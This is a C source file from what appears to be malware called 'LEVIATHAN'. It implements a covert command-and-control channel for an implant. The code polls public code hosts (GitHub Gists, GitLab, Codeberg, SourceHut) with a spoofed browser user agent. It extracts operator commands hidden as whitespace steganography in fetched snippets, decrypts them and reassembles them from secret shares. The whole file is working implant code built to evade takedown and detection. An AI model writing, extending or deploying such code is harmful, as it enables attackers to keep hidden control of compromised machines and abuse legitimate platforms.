/*
 * LEVIATHAN — DARK GIT MULTI-PLATFORM CHANNEL
 *
 * Uses multiple code hosting platforms as C2 dead drops.
 * No single point of failure — if GitHub bans the account,
 * GitLab/Gitea/Codeberg/SourceHut still work.
 *
 * Steganographic method: whitespace encoding
 *   The operator posts a code snippet (looks legitimate) with trailing
 *   whitespace that encodes binary data:
 *     - After each visible line, trailing spaces (0x20) and tabs (0x09)
 *       encode bits: 0x20 = 0, 0x09 = 1
 *     - 8 lines = 1 byte
 *   A 100-line gist carries 100 bits ≈ 12 bytes per fetch
 *
 * Platforms (all accessed via clearnet HTTPS, no Tor):
 *   - GitHub Gists (gist.githubusercontent.com)
 *   - GitLab Snippets (gitlab.com)
 *   - Gitea instances (codeberg.org, etc.)
 *   - SourceHut (paste.sr.ht)
 *   - Pastebin (as fallback)
 *
 * The implant rotates through platforms using the tick counter.
 * Both operator and implant compute the same rotation from shared state.
 */

#include "c2_puremath.h"

typedef struct {
    const wchar_t *host;
    const wchar_t *path;
    const wchar_t *ua;
} GitPlatform;

/* Platform rotation — multiple code hosts for resilience */
static const GitPlatform git_platforms[] = {
    { L"gist.githubusercontent.com",
      L"/OPERATOR/GIST_ID/raw/cmd.c",
      L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" },

    { L"gitlab.com",
      L"/OPERATOR/snippets/GIST_ID/raw/main/cmd.c",
      L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" },

    { L"codeberg.org",
      L"/OPERATOR/repo/raw/branch/main/cmd.c",
      L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" },

    { L"paste.sr.ht",
      L"/OPERATOR/cmd.c",
      L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" },

    { L"raw.githubusercontent.com",
      L"/OPERATOR/REPO/main/cmd.c",
      L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" }
};
#define GIT_PLATFORM_COUNT (sizeof(git_platforms) / sizeof(git_platforms[0]))

/* ═══════ Whitespace Steganography ═══════ */

/*
 * Encode: 8 bits per line of code via trailing whitespace
 *   After visible content: 0x20 = bit 0, 0x09 = bit 1
 *   8 lines encode 1 byte (MSB first)
 *
 * Decode: strip visible content, extract trailing whitespace bits
 */
static u32 ws_decode(const u8 *data, u32 len, u8 *out, u32 out_max) {
    u32 i = 0;
    u32 out_pos = 0;
    u8 current_byte = 0;
    int bit_count = 0;

    while (i < len && out_pos < out_max) {
        /* Skip to end of line */
        u32 line_start = i;
        while (i < len && data[i] != '\n') i++;

        /* Walk backwards from end of line to find trailing whitespace */
        if (i < len) {
            /* data[line_start..i-1] is the line (without \n) */
            u32 end = i;
            u32 ws_start = end;
            while (ws_start > line_start &&
                   (data[ws_start - 1] == ' ' || data[ws_start - 1] == '\t')) {
                ws_start--;
            }

            /* Extract bits from trailing whitespace (ws_start to end) */
            for (u32 j = ws_start; j < end; j++) {
                if (data[j] == '\t') {
                    current_byte = (current_byte << 1) | 1;
                    bit_count++;
                } else if (data[j] == ' ') {
                    current_byte = (current_byte << 1);
                    bit_count++;
                }

                if (bit_count == 8) {
                    out[out_pos++] = current_byte;
                    current_byte = 0;
                    bit_count = 0;
                    if (out_pos >= out_max) break;
                }
            }
        }
        i++;  /* skip \n */
    }

    /* Handle remaining bits (if any) */
    if (bit_count > 0 && out_pos < out_max) {
        current_byte <<= (8 - bit_count);
        out[out_pos++] = current_byte;
    }

    return out_pos;
}

/* pm_http_get is defined in c2_puremath.c (shared helper) */

/* ═══════ Dark Git Fetch ═══════ */

void c2_darkgit_fetch(void) {
    /* Rotate platform based on tick (both sides agree) */
    u32 plat_idx = (u32)(g_state.tick_count % GIT_PLATFORM_COUNT);
    const GitPlatform *plat = &git_platforms[plat_idx];

    /* Fetch the "code file" (actually contains steganographic payload) */
    u8 response[C2_MAX_PAYLOAD];
    u32 resp_len = pm_http_get(plat->host, plat->path, plat->ua,
                               response, sizeof(response));

    if (resp_len == 0) return;

    /* Decode whitespace steganography */
    u8 raw_share[256];
    u32 share_len = ws_decode(response, resp_len, raw_share, sizeof(raw_share));

    if (share_len == 0) return;

    /* Decrypt the share */
    u8 ch_key[32];
    u8 kdf_input[33];
    memcpy(kdf_input, g_state.master_key, 32);
    kdf_input[32] = (u8)CH_DARKGIT;
    pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
           (const u8*)&plat_idx, 1, ch_key, 32);

    u64 nonce = g_state.tick_count;
    pm_stream_xor(raw_share, share_len, ch_key, 32, nonce);

    /* Process for SSS reassembly */
    c2_sss_process_share((u8)CH_DARKGIT, raw_share, share_len);

    memset(raw_share, 0, sizeof(raw_share));
    memset(ch_key, 0, sizeof(ch_key));
}
